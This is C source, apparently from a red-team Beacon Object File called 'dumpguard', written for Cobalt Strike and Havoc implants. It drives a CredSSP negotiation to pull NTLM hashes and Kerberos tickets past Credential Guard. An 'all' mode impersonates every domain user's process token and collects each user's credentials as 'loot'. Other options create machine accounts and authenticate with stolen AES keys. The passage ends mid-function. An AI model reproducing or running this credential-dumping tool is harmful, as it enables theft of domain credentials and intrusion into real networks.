    SECURITY_STATUS sc = DgbAcquireCredentialsHandleW(
        NULL, L"TSSSP",
        SECPKG_CRED_OUTBOUND, NULL,
        &credEx, NULL, NULL, &cred, &exp);

    DGB_DBG("[DGB] AcquireCredentialsHandleW => 0x%08X", sc);

    if (sc != SEC_E_OK) {
        DGB_ERR( "[DGB] AcquireCredentialsHandle unsuccessful: 0x%08X", sc);
        MSVCRT$sprintf(g_lastFlowError, "AcquireCredentialsHandle => 0x%08X", sc);
        DgbServerFree(&srvCtx);
        return FALSE;
    }

    //cert pubkey for the binding hash + DER for the sspi loop inputs, both
    //from the per-run generated cert
    DGB_DBG("[DGB] cert pubkey length=%u", rc->pubkey.length);

    //sspi negotiation loop
    CtxtHandle ctx;
    MSVCRT$memset(&ctx, 0, sizeof(ctx));

    const BYTE* certPtr = rc->wire.data;
    ULONG certLen = rc->wire.length;

    BOOL firstRound = TRUE;
    int round = 0;
    DGB_BUFFER srvIn = {0};
    BOOL done = FALSE;
    BOOL flowOk = FALSE;

    while (!done && round < 10) {
        round++;
        DGB_DBG("[DGB] round %d", round);

        //setup input buffers
        SecBuffer inBufs[3];
        ULONG inCount = 0;
        MSVCRT$memset(inBufs, 0, sizeof(inBufs));

        if (firstRound) {
            inBufs[0].BufferType = SECBUFFER_PKG_PARAMS;
            inBufs[0].pvBuffer = (void*)certPtr;
            inBufs[0].cbBuffer = certLen;
            inCount = 1;
        } else {
            if (srvIn.data && srvIn.length > 0) {
                inBufs[0].BufferType = SECBUFFER_TOKEN;
                inBufs[0].pvBuffer = srvIn.data;
                inBufs[0].cbBuffer = srvIn.length;
            }
            inBufs[1].BufferType = SECBUFFER_TOKEN;
            inBufs[1].pvBuffer = (void*)certPtr;
            inBufs[1].cbBuffer = certLen;
            inCount = 3;
        }

        SecBufferDesc inDesc;
        inDesc.ulVersion = SECBUFFER_VERSION;
        inDesc.cBuffers = inCount;
        inDesc.pBuffers = inBufs;

        //output buffer
        SecBuffer outTok;
        MSVCRT$memset(&outTok, 0, sizeof(outTok));
        outTok.BufferType = SECBUFFER_TOKEN;

        SecBufferDesc outDesc;
        outDesc.ulVersion = SECBUFFER_VERSION;
        outDesc.cBuffers = 1;
        outDesc.pBuffers = &outTok;

        ULONG attrsOut = 0;
        TimeStamp ctxExp;

        sc = DgbInitializeSecurityContextW(
            &cred,
            firstRound ? NULL : &ctx,
            (LPWSTR)spn,
            ISC_REQ_ALLOCATE_MEMORY,
            0,
            SECURITY_NATIVE_DREP,
            inCount ? &inDesc : NULL,
            0,
            &ctx,
            &outDesc,
            &attrsOut,
            &ctxExp);

        firstRound = FALSE;

        if (sc != SEC_E_OK && sc != SEC_I_CONTINUE_NEEDED &&
            sc != SEC_I_COMPLETE_NEEDED && sc != SEC_I_COMPLETE_AND_CONTINUE) {
            DGB_ERR( "[DGB] InitializeSecurityContext unsuccessful: 0x%08X", sc);
            if (sc == 0x80090342) {
                //SEC_E_KDC_UNKNOWN_ETYPE: the local credssp client's TGS-REQ
                //and the account have no etype in common - classic case is an
                //RC4-only account (msDS-SupportedEncryptionTypes=4) on a
                //modern (AES-only-offering) client. the account must permit
                //AES too (value 28 = RC4|AES128|AES256)
                BeaconPrintf(CALLBACK_ERROR,
                    "[DGB] SEC_E_KDC_UNKNOWN_ETYPE: the client and the account share no encryption type - "
                    "if the account was stamped RC4-only (4), set "
                    "msDS-SupportedEncryptionTypes=28 (RC4|AES128|AES256)");
            }
            MSVCRT$sprintf(g_lastFlowError, "ISC=0x%08X", sc);
            break;
        }

        //get client output
        DGB_BUFFER c2s = {0};
        if (outTok.cbBuffer && outTok.pvBuffer) {
            DgbBufInit(&c2s, outTok.cbBuffer);
            DgbBufAppend(&c2s, (uint8_t*)outTok.pvBuffer, outTok.cbBuffer);
            DgbFreeContextBuffer(outTok.pvBuffer);
        }

        if (sc == SEC_E_OK && c2s.length == 0) {
            done = TRUE;
            DgbBufFree(&c2s);
            break;
        }

        //store tsssp ctx for ntlm extraction
        srvCtx.tssspCtxHigh = ctx.dwUpper;

        //clear previous server input
        DgbBufFree(&srvIn);

        //server side processing
        if (round == 4) {
            //ktstage:90 - rounds 1-3 + AS-REQ completed; stop before the
            //round-4 CredIso credential extraction
            if (KT_GATE(90, "round 4 (CredIso credential extraction)")) {
                DgbBufFree(&c2s);
                break;
            }
            DGB_DBG("[DGB] round 4: tsssp ctx upper=0x%p lower=0x%p",
                (void*)ctx.dwUpper, (void*)ctx.dwLower);
            //round 4 extract ntlm - success = hash line actually printed
            flowOk = handle_round4(&srvCtx, &c2s, ntlmv2, kerbtgs, tgsSpn, tgsDomain);
            if (!flowOk) {
                MSVCRT$sprintf(g_lastFlowError, "NTLM extraction unsuccessful (see the errors above)");
            }
            done = TRUE;
        } else if (round == 3) {
            //round 3 pubkeyauth
            if (!DgbServerRound3(&srvCtx, &c2s, &rc->pubkey, &srvIn)) {
                DGB_ERR( "[DGB] round 3 unsuccessful");
                MSVCRT$sprintf(g_lastFlowError, "round 3 (pubkeyauth) unsuccessful");
                DgbBufFree(&c2s);
                break;
            }
        } else if (round == 2) {
            //round 2 ap-req -> ap-rep
            if (!DgbServerRound2(&srvCtx, &c2s, &srvIn)) {
                DGB_ERR( "[DGB] round 2 unsuccessful");
                MSVCRT$sprintf(g_lastFlowError, "round 2 (AP-REQ) unsuccessful");
                DgbBufFree(&c2s);
                break;
            }
        } else if (round == 1) {
            //round 1 tgt-req -> tgt-reply
            if (!DgbServerRound1(&srvCtx, &c2s, &srvIn)) {
                DGB_ERR( "[DGB] round 1 unsuccessful");
                MSVCRT$sprintf(g_lastFlowError, "round 1 (AS-REQ) unsuccessful");
                DgbBufFree(&c2s);
                break;
            }
        }

        DgbBufFree(&c2s);
    }

    //cleanup
    DgbBufFree(&srvIn);
    DgbDeleteSecurityContext(&ctx);
    DgbFreeCredentialsHandle(&cred);
    DgbServerFree(&srvCtx);

    DGB_DBG("[DGB] done");
    return flowOk;
}


//target all: enumerate processes, find unique domain identities, impersonate
//each and run the self flow under that token (reference:
//main.c perform_rcg_dump_all).
//non-verbose: per-identity results are accumulated into a curated block
//(one flush at the end) instead of fragmented chunks. verbose: streamed.

static void run_dump_all(
    const wchar_t* domain,
    const wchar_t* username,
    const wchar_t* password,
    const wchar_t* spn,
    BOOL rainbow,
    BOOL ntlmv2,
    const DGB_RUN_CERT* rc,
    BOOL kerbtgs,
    const wchar_t* tgsSpn,
    const wchar_t* tgsDomain,
    BOOL luidTarget,
    ULONGLONG luidValue)
{
    uint32_t dumped = 0, failed = 0, skipped = 0, blSkipped = 0;
    BOOL luidMatched = FALSE;

    if (!g_api.pOpenProcessToken || !g_api.pGetTokenInformation ||
        !g_api.pImpersonateLoggedOnUser || !g_api.pRevertToSelf) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] all: advapi32 token exports unavailable");
        return;
    }

    //non-verbose: accumulate curated output; downgrade flow chatter to debug
    DGB_OUT_ACC dumpAcc = {0}, failAcc = {0};
    BOOL accInitOk = DgbOutAccInit(&dumpAcc) & DgbOutAccInit(&failAcc);
    BOOL useAcc = (!g_dgbVerbose && accInitOk);
    if (useAcc) {
        g_dgbOutSink = &dumpAcc;
        g_dgbFlowQuiet = 1;
    }

    DGB_SID_ENTRY* seen = (DGB_SID_ENTRY*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
        (DGB_ALL_MAX_SIDS + 64) * sizeof(DGB_SID_ENTRY));
    uint32_t seenCount = 0;
    //filtered-out local identities (log-line dedupe) - heap, keeps the
    //stack frame under the 4K chkstk threshold
    DGB_SID_ENTRY* filteredSeen = seen ? (seen + DGB_ALL_MAX_SIDS) : NULL;
    uint32_t filteredCount = 0;

    //targeted mode: unique session authids seen (dedupe for the verbose
    //candidate list - one line per session, not one per process)
    ULONGLONG* seenAuthIds = luidTarget
        ? (ULONGLONG*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT, 64 * sizeof(ULONGLONG))
        : NULL;
    uint32_t seenAuthCount = 0;

    HANDLE snap = KERNEL32$CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] all: CreateToolhelp32Snapshot returned err=%u",
            (unsigned)DGB_GetLastError());
        if (seen) LocalFree(seen);
        if (seenAuthIds) LocalFree(seenAuthIds);
        g_dgbOutSink = NULL;
        g_dgbFlowQuiet = 0;
        if (accInitOk) {
            DgbOutAccFree(&dumpAcc);
            DgbOutAccFree(&failAcc);
        }
        return;
    }

    PROCESSENTRY32W pe;
    MSVCRT$memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);

    if (KERNEL32$Process32FirstW(snap, &pe)) {
        do {
            DWORD gle = 0;
            //pid 0 is the snapshot's idle pseudo-entry (OpenProcess fails
            //with ERROR_INVALID_PARAMETER) - count it with the never-touch
            //list rather than as an access skip
            if (pe.th32ProcessID == 0 || is_skip_process(pe.szExeFile)) {
                blSkipped++;
                continue;
            }
            HANDLE hProc = KERNEL32$OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe.th32ProcessID);
            if (!hProc) {
                gle = DGB_GetLastError();
                skipped++;
                log_skip(&pe, "OpenProcess", gle);
                continue;
            }

            //one open per process: all-mode is gated to SYSTEM, which every
            //token DACL grants full control - QUERY|DUPLICATE cannot fail on
            //access grounds, so the identity read and the impersonation share
            //this handle
            HANDLE hTok = NULL;
            if (!g_api.pOpenProcessToken(hProc, TOKEN_QUERY | TOKEN_DUPLICATE, &hTok)) {
                gle = DGB_GetLastError();
                skipped++;
                log_skip(&pe, "OpenProcessToken", gle);
                KERNEL32$CloseHandle(hProc);
                continue;
            }

            BYTE tokBuf[256];
            MSVCRT$memset(tokBuf, 0, sizeof(tokBuf));
            DWORD tokLen = 0;
            TOKEN_USER* tu = (TOKEN_USER*)tokBuf;
            const uint8_t* sid = NULL;
            uint32_t sLen = 0;
            if (g_api.pGetTokenInformation(hTok, TokenUser, tokBuf, sizeof(tokBuf), &tokLen) &&
                tu->User.Sid) {
                sid = (const uint8_t*)tu->User.Sid;
                sLen = sid_len_bytes(sid);
            }

            //targeted mode: the token's AuthenticationId (TokenStatistics)
            //is the logon-session LUID shown by triage
            ULONGLONG authId = 0;
            BOOL authIdOk = FALSE;
            if (luidTarget) {
                BYTE statBuf[96];
                MSVCRT$memset(statBuf, 0, sizeof(statBuf));
                DWORD statLen = 0;
                TOKEN_STATISTICS* tstat = (TOKEN_STATISTICS*)statBuf;
                if (g_api.pGetTokenInformation(hTok, TokenStatistics, statBuf, sizeof(statBuf), &statLen) &&
                    statLen >= sizeof(TOKEN_STATISTICS)) {
                    authId = ((ULONGLONG)(ULONG)tstat->AuthenticationId.HighPart << 32) |
                             (ULONG)tstat->AuthenticationId.LowPart;
                    authIdOk = TRUE;
                }
            }

            if (!sid || sLen > 68 || !is_domain_sid_bytes(sid, sLen)) {
                KERNEL32$CloseHandle(hTok);
                KERNEL32$CloseHandle(hProc);
                continue;
            }

            //targeted mode: gate BEFORE any duplicate-open/impersonation
            //work - non-target sessions are identified (read-only QUERY +
            //name lookup) and passed over silently; only the named luid is
            //ever attempted. candidate lines are deduped by authid (one per
            //session, never one per process)
            if (luidTarget) {
                wchar_t accName[128], domName[128];
                accName[0] = 0;
                domName[0] = 0;
                if (g_api.pLookupAccountSidW) {
                    DWORD accLen = 128, domLen = 128;
                    SID_NAME_USE use;
                    g_api.pLookupAccountSidW(NULL, (PSID)sid, accName, &accLen, domName, &domLen, &use);
                }

                //local machine accounts are never the session we want
                wchar_t compName[64];
                DWORD compLen = 64;
                compName[0] = 0;
                KERNEL32$GetComputerNameW(compName, &compLen);
                if (domName[0] && compName[0] && wstr_ieq(domName, compName)) {
                    KERNEL32$CloseHandle(hTok);
                    KERNEL32$CloseHandle(hProc);
                    continue;
                }

                if (!authIdOk || authId != luidValue) {
                    //record each unique session once for the verbose
                    //seen-list; then move on without touching anything
                    if (authIdOk) {
                        BOOL already = FALSE;
                        for (uint32_t a = 0; a < seenAuthCount; a++) {
                            if (seenAuthIds[a] == authId) { already = TRUE; break; }
                        }
                        if (!already && seenAuthCount < 64) {
                            seenAuthIds[seenAuthCount++] = authId;
                            char lid[24];
                            fmt_authid(authId, lid, sizeof(lid));
                            DGB_DBG("[DGB] luid: skipping candidate %ls\\%ls authid=%s (not the target)",
                                domName, accName, lid);
                        }
                    }
                    KERNEL32$CloseHandle(hTok);
                    KERNEL32$CloseHandle(hProc);
                    continue;
                }

                luidMatched = TRUE;
                {
                    char lid[24];
                    fmt_authid(authId, lid, sizeof(lid));
                    DGB_DBG("[DGB] luid: target found: %ls\\%ls authid=%s", domName, accName, lid);
                }
            }

            if (seen && sid_list_contains(seen, seenCount, sid, sLen)) {
                KERNEL32$CloseHandle(hTok);
                KERNEL32$CloseHandle(hProc);
                continue;
            }

            char sidStr[96];
            sid_to_str(sid, sidStr, sizeof(sidStr));

            //exclude LOCAL machine accounts: LookupAccountSidW returns the
            //owning domain; skip when it equals the local computer name.
            //(also gives us the account name for logging)
            wchar_t accName[128], domName[128];
            accName[0] = 0;
            domName[0] = 0;
            if (g_api.pLookupAccountSidW) {
                DWORD accLen = 128, domLen = 128;
                SID_NAME_USE use;
                if (!g_api.pLookupAccountSidW(NULL, (PSID)sid, accName, &accLen, domName, &domLen, &use)) {
                    accName[0] = 0;
                    domName[0] = 0;
                    DGB_DBG("[DGB] all: LookupAccountSidW unsuccessful for %s (err=%u)",
                        sidStr, (unsigned)DGB_GetLastError());
                }
            }
            wchar_t compName[64];
            DWORD compLen = 64;
            compName[0] = 0;
            KERNEL32$GetComputerNameW(compName, &compLen);
            if (domName[0] && compName[0] && wstr_ieq(domName, compName)) {
                //filtered out - not counted as an error/skip; log once per
                //unique filtered identity
                if (!filteredSeen || !sid_list_contains(filteredSeen, filteredCount, sid, sLen)) {
                    if (filteredSeen && filteredCount < 64) {
                        filteredSeen[filteredCount].len = (uint8_t)sLen;
                        MSVCRT$memcpy(filteredSeen[filteredCount].bytes, sid, sLen);
                        filteredCount++;
                    }
                    DGB_DBG("[DGB] all: ignoring local account %ls\\%ls (%s)", domName, accName, sidStr);
                }
                KERNEL32$CloseHandle(hTok);
                KERNEL32$CloseHandle(hProc);
                continue;
            }

            if (g_api.pImpersonateLoggedOnUser(hTok)) {
                if (accName[0]) {
                    DGB_DBG("[DGB] all: assuming identity %ls\\%ls (%s)", domName, accName, sidStr);
                } else {
                    DGB_DBG("[DGB] all: assuming identity %s", sidStr);
                }

                //dedupe on ATTEMPT (not on success): one flow per unique
                //identity per run, regardless of outcome
                if (seen && seenCount < DGB_ALL_MAX_SIDS) {
                    seen[seenCount].len = (uint8_t)sLen;
                    MSVCRT$memcpy(seen[seenCount].bytes, sid, sLen);
                    seenCount++;
                }

                BOOL flowOk = run_dump_flow(domain, username, password, spn, rainbow, ntlmv2, rc,
                    kerbtgs, tgsSpn, tgsDomain);
                //RevertToSelf on EVERY path out of the flow
                g_api.pRevertToSelf();
                if (flowOk) {
                    dumped++;
                } else {
                    failed++;
                    if (useAcc) {
                        if (accName[0]) {
                            DgbOutAccPrintf(&failAcc, "  %ls\\%ls  %s\n",
                                domName, accName,
                                g_lastFlowError[0] ? g_lastFlowError : "see the errors above");
                        } else {
                            DgbOutAccPrintf(&failAcc, "  %s  %s\n", sidStr,
                                g_lastFlowError[0] ? g_lastFlowError : "see the errors above");
                        }
                    } else {
                        BeaconPrintf(CALLBACK_ERROR, "[DGB] all: identity %s unsuccessful (%s)",
                            sidStr, g_lastFlowError[0] ? g_lastFlowError : "see the errors above");
                    }
                }

                //targeted mode: the named luid has been handled (success or
                //failure) - the walk stops here; nothing after the summary
                if (luidTarget) {
                    KERNEL32$CloseHandle(hTok);
                    KERNEL32$CloseHandle(hProc);
                    break;
                }
            } else {
                gle = DGB_GetLastError();
                DGB_DBG("[DGB] all: ImpersonateLoggedOnUser unsuccessful for %s (gle=%u)", sidStr, gle);
                if (luidTarget) {
                    //the target session exists but its token can't be
                    //impersonated - that IS the outcome, not a skip
                    failed++;
                    KERNEL32$CloseHandle(hTok);
                    KERNEL32$CloseHandle(hProc);
                    break;
                }
                skipped++;
                log_skip(&pe, "ImpersonateLoggedOnUser", gle);
            }

            KERNEL32$CloseHandle(hTok);
            KERNEL32$CloseHandle(hProc);
        } while (KERNEL32$Process32NextW(snap, &pe));
    }

    KERNEL32$CloseHandle(snap);
    if (seen) LocalFree(seen);
    if (seenAuthIds) LocalFree(seenAuthIds);

    //curated block: dumped loot first, failures second, summary last -
    //flushed even if some identity's flow errored (loot is preserved)
    if (useAcc) {
        g_dgbOutSink = NULL;
        g_dgbFlowQuiet = 0;

        if (dumpAcc.len > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DGB] identities dumped:");
            DgbOutAccFlush(&dumpAcc);
        }
        if (failAcc.len > 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DGB] identities that failed:");
            DgbOutAccFlush(&failAcc);
        }
    }

    if (luidTarget && !luidMatched) {
        char lid[24];
        fmt_authid(luidValue, lid, sizeof(lid));
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] luid %s: no matching logon session among the accessible process tokens "
            "(SYSTEM is required for foreign sessions; rerun with verbose to list the luids seen)", lid);
    }

    if (luidTarget) {
        char lid[24];
        fmt_authid(luidValue, lid, sizeof(lid));
        //in targeted mode the summary accounts for the target only - process
        //access noise (skipped) is not a session outcome
        BeaconPrintf(CALLBACK_OUTPUT, "[DGB] luid:%s: %u dumped, %u unsuccessful",
            lid, dumped, failed);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[DGB] all: %u dumped, %u unsuccessful, %u skipped (access denied), %u system processes skipped",
            dumped, failed, skipped, blSkipped);
    }

    if (accInitOk) {
        DgbOutAccFree(&dumpAcc);
        DgbOutAccFree(&failAcc);
    }
}


//bof entry point

#ifdef BOF

//detect the cobalt strike packed-args layout: bof_pack(..., "z", s) produces
//[4-byte total length][4-byte string length][string bytes], where the total
//length counts everything after itself. a raw havoc arg string is nul-free,
//so its first 4 bytes can never equal alen-4 for a small alen.

static BOOL looks_like_packed_args(const char* args, int alen)
{
    if (!args || alen < 8) return FALSE;

    uint32_t total = 0;
    uint32_t slen = 0;
    MSVCRT$memcpy(&total, args, 4);
    MSVCRT$memcpy(&slen, args + 4, 4);

    if (total != (uint32_t)(alen - 4)) return FALSE;
    if (slen == 0 || slen > (uint32_t)(alen - 8)) return FALSE;
    return TRUE;
}

//raw havoc arg strings are nul-free text; nul bytes early in the buffer
//mean binary (some packed variant the strict heuristic didn't match)

static BOOL looks_binary(const char* args, int alen)
{
    if (!args) return FALSE;
    int n = alen < 8 ? alen : 8;
    for (int i = 0; i < n - 1; i++) {  //tolerate a trailing nul
        if (args[i] == 0) return TRUE;
    }
    return FALSE;
}

static BOOL str_printable(const char* s)
{
    if (!s || !*s) return FALSE;
    for (; *s; s++) {
        unsigned char c = (unsigned char)*s;
        if (c < 0x20 || c > 0x7E) return FALSE;
    }
    return TRUE;
}

static void go_impl(char* args, int alen);

void go(char* args, int alen)
{
    char* rawArgs = args;
    int rawLen = alen;
    char* localCopy = NULL;

    //normalize CS-packed args back to the raw space-separated string.
    //try when the strict heuristic matches, but also whenever the buffer is
    //clearly binary - never silently space-split a binary buffer again
    BOOL heuristic = looks_like_packed_args(args, alen);
    if (heuristic || looks_binary(args, alen)) {
        datap parser;
        MSVCRT$memset(&parser, 0, sizeof(parser));
        BeaconDataParse(&parser, args, alen);

        int elen = 0;
        char* extracted = BeaconDataExtract(&parser, &elen);
        if (extracted && elen > 1 && str_printable(extracted)) {
            //BeaconDataExtract hands back a beacon-owned copy; copy again into
            //our own LocalAlloc'd buffer since parse_args mutates in place.
            //(the beacon buffer is left alone: no BeaconDataFree in our beacon.h,
            //and its import may not resolve on all loaders)
            localCopy = (char*)LocalAlloc(LMEM_FIXED, elen + 1);
            if (localCopy) {
                MSVCRT$memcpy(localCopy, extracted, elen);
                localCopy[elen] = 0;
                rawArgs = localCopy;
                rawLen = elen;
            }
        }

        if (!localCopy && heuristic) {
            //matched the packed layout but yielded no sane string - do NOT
            //fall through to raw-parsing binary as a command line
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] packed arguments are malformed (CNA/loader mismatch)");
            return;
        }
        //only-looked-binary case: extraction failed, fall back to raw text
    }

    go_impl(rawArgs, rawLen);

    //balance the per-run WSAStartup/refcounts and clear init state
    DgbApiCleanup();

    if (localCopy) LocalFree(localCopy);
}

static void go_impl(char* args, int alen)
{
//parse args: domain username password [spn] [keywords]
//or: addcomputer [name] [domain]
//positional tokens are the real arguments in order. note: havoc's
//inline-execute consumes the first token itself before the BOF sees the
//buffer, so havoc users must prefix a dummy token (e.g. "x"); CS packs
//everything verbatim, no dummy (see dumpguard.cna)
    char* argv[8] = {0};
    int argc = parse_args(args, alen, argv, 8);

    //scan for keywords in any position; remaining tokens stay positional
    BOOL rainbow = FALSE;
    BOOL triage = FALSE;
    BOOL addcomputer = FALSE;
    BOOL removecomputer = FALSE;
    BOOL ntlmv2 = FALSE;
    BOOL allMode = FALSE;
    BOOL kerbtgs = FALSE;
    char* pos[8] = {0};
    int npos = 0;
    //reset all cross-run global state so repeated inline-execute runs in the
    //same beacon don't inherit the previous run's flags
    g_dgbVerbose = 0;
    g_dgbFlowQuiet = 0;
    g_dgbOutSink = NULL;
    g_dgbLegacyAsreq = 0;
    g_dgbKdcOverride[0] = 0;
    g_dgbKdcLinePrinted = 0;
    g_tgsSpn[0] = 0;
    g_tgsDomain[0] = 0;
    g_targetLuidSet = FALSE;
    g_targetLuid = 0;
    g_ktStage = -1;
    g_ktStopped = 0;
    g_ktKeyRaw = 0;
    g_ktCname[0] = 0;
    g_ktAuthEmpty = 0;
    g_ktCksumNull = 0;
    g_ktCtype = 0;
    g_ktNeg = 0;
    g_ktTill[0] = 0;
    g_dgbKeyMode = DGB_KEYMODE_NONE;
    g_dgbKeyLen = 0;
    //wipe key material from any previous run in this beacon (operator-supplied
    //hash bytes, credssp session key, kerbtgs CG blob)
    MSVCRT$memset(g_dgbKeyBytes, 0, sizeof(g_dgbKeyBytes));
    DgbCredsspResetState();
    DgbKerbtgsResetState();
    for (int i = 0; i < argc; i++) {
#ifdef DGB_PROD
        //prod: the debug knobs are not present. abort on any of them rather
        //than silently running a different operation than the operator asked
        //(e.g. ktstage:1 on prod must not become a full mint)
        if (str_istarts(argv[i], "ktstage:") || str_istarts(argv[i], "ktkey:") ||
            str_istarts(argv[i], "ktauth:") || str_istarts(argv[i], "ktcksum:") ||
            str_istarts(argv[i], "ktctype:") || str_istarts(argv[i], "ktcname:") ||
            str_istarts(argv[i], "kttill:") ||
            str_ieq(argv[i], "ktneg")) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] the debug knob '%s' is compiled out of prod builds", argv[i]);
            return;
        }
        if (str_ieq(argv[i], "verbose")) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DGB] verbose/debug output is compiled out of prod builds");
            continue;
        }
#endif
        if (str_ieq(argv[i], "verbose")) { g_dgbVerbose = 1; continue; }
        if (str_ieq(argv[i], "rainbow")) { rainbow = TRUE; continue; }
        if (str_ieq(argv[i], "triage")) { triage = TRUE; continue; }
        if (str_ieq(argv[i], "addcomputer")) { addcomputer = TRUE; continue; }
        if (str_ieq(argv[i], "removecomputer")) { removecomputer = TRUE; continue; }
        if (str_ieq(argv[i], "legacyasreq")) { g_dgbLegacyAsreq = 1; continue; }
        if (str_ieq(argv[i], "ntlmv2")) { ntlmv2 = TRUE; continue; }
        if (str_ieq(argv[i], "all")) { allMode = TRUE; continue; }
        if (str_ieq(argv[i], "kerbtgs")) { kerbtgs = TRUE; continue; }
        if (str_istarts(argv[i], "tgsdomain:") && argv[i][10]) {
            ansi_to_wide(argv[i] + 10, g_tgsDomain, 256);
            continue;
        }
        if (str_istarts(argv[i], "tgs:") && argv[i][4]) {
            ansi_to_wide(argv[i] + 4, g_tgsSpn, 256);
            continue;
        }
        if (str_istarts(argv[i], "kdc:") && argv[i][4]) {
            //explicit KDC override: kdc:<hostname>
            ansi_to_wide(argv[i] + 4, g_dgbKdcOverride, 260);
            continue;
        }
        if (str_istarts(argv[i], "luid:") && argv[i][5]) {
            //targeted identity: luid:<hex> (0x prefix optional)
            if (!parse_hex64(argv[i] + 5, &g_targetLuid)) {
                BeaconPrintf(CALLBACK_ERROR,
                    "[DGB] luid: '%s' is not valid hex (expected e.g. luid:0xF971057)",
                    argv[i] + 5);
                return;
            }
            g_targetLuidSet = TRUE;
            continue;
        }
        //key-material auth vehicle: supply the account's precomputed AES key
        //instead of its plaintext password (operational - kept in prod builds)
        if (str_istarts(argv[i], "aes128:") && argv[i][7]) {
            if (!parse_hex_bytes(argv[i] + 7, g_dgbKeyBytes, 16)) {
                BeaconPrintf(CALLBACK_ERROR,
                    "[DGB] aes128: wants 32 hex chars (the account's AES128 key)");
                return;
            }
            g_dgbKeyMode = DGB_KEYMODE_AES128;
            g_dgbKeyLen = 16;
            continue;
        }
        if (str_istarts(argv[i], "aes256:") && argv[i][7]) {
            if (!parse_hex_bytes(argv[i] + 7, g_dgbKeyBytes, 32)) {
                BeaconPrintf(CALLBACK_ERROR,
                    "[DGB] aes256: wants 64 hex chars (the account's AES256 key)");
                return;
            }
            g_dgbKeyMode = DGB_KEYMODE_AES256;
            g_dgbKeyLen = 32;
            continue;
        }
#ifndef DGB_PROD
        if (str_istarts(argv[i], "ktstage:") && argv[i][8]) {
            //kerbtgs crash bisection: stop cleanly before RPC-touching call N
            uint32_t st = 0;
            if (!parse_dec32(argv[i] + 8, &st) || st > 99) {
                BeaconPrintf(CALLBACK_ERROR,
                    "[DGB] ktstage: '%s' is not a valid stage (expected e.g. ktstage:1)", argv[i] + 8);
                return;
            }
            g_ktStage = (int)st;
            continue;
        }
        if (str_ieq(argv[i], "ktkey:raw")) { g_ktKeyRaw = 1; continue; }
        if (str_ieq(argv[i], "ktkey:peel")) { g_ktKeyRaw = 0; continue; }
        if (str_ieq(argv[i], "ktauth:empty")) { g_ktAuthEmpty = 1; continue; }
        if (str_ieq(argv[i], "ktauth:ref")) { g_ktAuthEmpty = 0; continue; }
        if (str_ieq(argv[i], "ktcksum:null")) { g_ktCksumNull = 1; continue; }
        if (str_ieq(argv[i], "ktcksum:ref")) { g_ktCksumNull = 0; continue; }
        if (str_istarts(argv[i], "ktctype:") && argv[i][8]) {
            //kerbtgs checksum-type override (signed decimal, e.g. 16 or -138)
            int32_t ct = 0;
            if (!parse_deci(argv[i] + 8, &ct)) {
                BeaconPrintf(CALLBACK_ERROR,
                    "[DGB] ktctype: '%s' is not a valid value (signed decimal, e.g. ktctype:16 or ktctype:-138)",
                    argv[i] + 8);
                return;
            }
            g_ktCtype = ct;
            continue;
        }
        if (str_ieq(argv[i], "ktneg")) { g_ktNeg = 1; continue; }
        if (str_istarts(argv[i], "kttill:") && argv[i][7]) {
            //TGS-REQ till override: '2100' (legacy placeholder) or a 15-char
            //GeneralizedTime (validated at use)
            uint32_t ti = 0;
            for (; argv[i][7 + ti] && ti < sizeof(g_ktTill) - 1; ti++) g_ktTill[ti] = argv[i][7 + ti];
            g_ktTill[ti] = 0;
            continue;
        }
        if (str_istarts(argv[i], "ktcname:") && argv[i][8]) {
            //kerbtgs authenticator client-name override (experiment knob)
            ansi_to_wide(argv[i] + 8, g_ktCname, 128);
            continue;
        }
#endif
        if (npos < 8) pos[npos++] = argv[i];
    }

    DGB_DBG("[DGB] argc=%d npos=%d verbose=%d rainbow=%d triage=%d addcomputer=%d ntlmv2=%d all=%d kerbtgs=%d",
        argc, npos, g_dgbVerbose, rainbow, triage, addcomputer, ntlmv2, allMode, kerbtgs);

    //kerbtgs needs a target spn before we touch the network
    if (kerbtgs && !g_tgsSpn[0]) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] kerbtgs: a target SPN is required - pass tgs:<svc/host> "
            "(e.g. dumpguard <domain> <user> <pass> kerbtgs tgs:cifs/dc01.domain.local)");
        return;
    }

    //sanity: positionals must be printable text - garbage here means a
    //binary buffer was parsed as a command line (CNA/loader mismatch).
    //fail before any network traffic (a wrong-realm AS-REQ is noisy)
    for (int i = 0; i < npos; i++) {
        if (!str_printable(pos[i])) {
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] arguments malformed - a positional token is non-printable (CNA/loader mismatch?)");
            return;
        }
    }

    //triage mode: list logon sessions + kerberos ticket caches, no creds needed
    if (triage) {
        if (!DgbApiInit()) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] API initialisation failed");
            return;
        }
        DgbTriageRun();
        return;
    }

    //addcomputer mode: create a machine account via LDAPS with the current
    //token. args: addcomputer [name] [domain] [ldap] [dc:<hostname>]
    //('ldap' keyword = plain ldap/389 with SASL seal instead of ldaps/636;
    //dc: overrides DC targeting entirely)
    if (addcomputer) {
        if (!DgbApiInit()) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] API initialisation failed");
            return;
        }
        BOOL plainLdap = FALSE;
        char* dcOverrideA = NULL;
        char* acPos[8] = {0};
        int nAcPos = 0;
        for (int i = 0; i < npos; i++) {
            if (str_ieq(pos[i], "ldap")) { plainLdap = TRUE; continue; }
            if (str_istarts(pos[i], "dc:") && pos[i][3]) { dcOverrideA = pos[i] + 3; continue; }
            acPos[nAcPos++] = pos[i];
        }
        wchar_t acName[64];
        wchar_t acDomain[256];
        wchar_t acDc[256];
        acName[0] = 0;
        acDomain[0] = 0;
        acDc[0] = 0;
        if (nAcPos > 0) ansi_to_wide(acPos[0], acName, 64);
        if (nAcPos > 1) ansi_to_wide(acPos[1], acDomain, 256);
